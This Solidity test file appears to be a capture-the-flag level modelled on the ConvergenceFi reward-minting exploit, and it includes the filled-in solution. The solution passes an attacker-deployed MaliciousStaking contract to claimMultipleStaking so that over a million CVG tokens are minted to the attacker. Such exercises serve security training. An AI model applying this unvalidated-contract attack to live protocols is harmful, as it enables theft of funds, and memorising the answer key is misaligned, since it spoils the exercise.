// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {CVGToken, CvxRewardDistributor, StakingPositionService} from "@src/1_ConvergenceFi/CvxRewards.sol";
import {MaliciousStaking} from "@exploits/1_ConvergenceFi_Exploit.sol";

contract CvxRewardsTest is Test {
    // ATTENTION! 
    // YOU CAN'T CHANGE states, constructor AND isSolved()
    CVGToken public cvgToken;
    CvxRewardDistributor public distributor;
    StakingPositionService public service1;
    StakingPositionService public service2;

    constructor() {
        // Token deployment
        cvgToken = new CVGToken();

        // Distributor contract deployment
        distributor = new CvxRewardDistributor(address(cvgToken));

        // Setting up minting role.
        cvgToken.setMinter(address(distributor));

        // Deploying two instances of the staking contract
        service1 = new StakingPositionService();
        service2 = new StakingPositionService();

        cvgToken.renounceOwnership();
    }

    function testExploitLevel() public {
        /* YOUR EXPLOIT GOES HERE */

        // solution
        MaliciousStaking attackContract = new MaliciousStaking();
        uint256[] memory tokenIds = new uint256[](1);
        address[] memory contracts = new address[](1);
        tokenIds[0] = 0;
        contracts[0] = address(attackContract);
        distributor.claimMultipleStaking(tokenIds, contracts);
        //----------

        assertTrue(checkSuccess(), "Exploit failed: Balance is not enough");
    }

    // GOAL: Get the required amount of tokens to your address.
    function checkSuccess() internal view returns (bool) {
        return cvgToken.balanceOf(address(this)) > 1_000_000 * 10 ** 18;
    }
}
